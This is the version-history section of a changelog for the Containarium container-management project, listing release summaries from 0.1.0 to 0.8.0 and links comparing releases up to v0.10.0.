- **0.8.0** (2026-02-27) - Sentinel TLS Cert Sync, Status Page, Management SSH, Sentinel Design Doc
- **0.7.0** (2026-02-25) - Collaborator Permissions, Docker CE Stack, Service Install, Daemon Config Persistence
- **0.6.0** (2026-02-15) - Per-Container Traffic Monitoring, Docker to Podman Migration
- **0.5.0** (2026-02-10) - Security Hardening Release (5 critical fixes)
- **0.4.0** (2026-01-25) - App Hosting, Auto-Provisioned Core Services, Network Topology
- **0.3.0** (2026-01-15) - Web UI Dashboard, Container Metrics, WebSocket Terminal
- **0.2.0** (2025-01-12) - Resize command, mTLS support, production readiness
- **0.1.0** (Initial release) - Basic container management, SSH jump server

[v0.10.0]: https://github.com/FootprintAI/Containarium/compare/0.9.1...v0.10.0
[0.9.1]: https://github.com/FootprintAI/Containarium/compare/0.9.0...0.9.1
[0.9.0]: https://github.com/FootprintAI/Containarium/compare/0.8.2...0.9.0
[0.8.2]: https://github.com/FootprintAI/Containarium/compare/0.8.1...0.8.2
[0.8.1]: https://github.com/FootprintAI/Containarium/compare/0.8.0...0.8.1
[0.8.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.8.0
[0.7.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.7.0
[0.6.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.6.0
[0.5.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.5.0
[0.4.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.4.0
[0.3.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.3.0
[0.2.0]: https://github.com/FootprintAI/Containarium/releases/tag/0.2.0
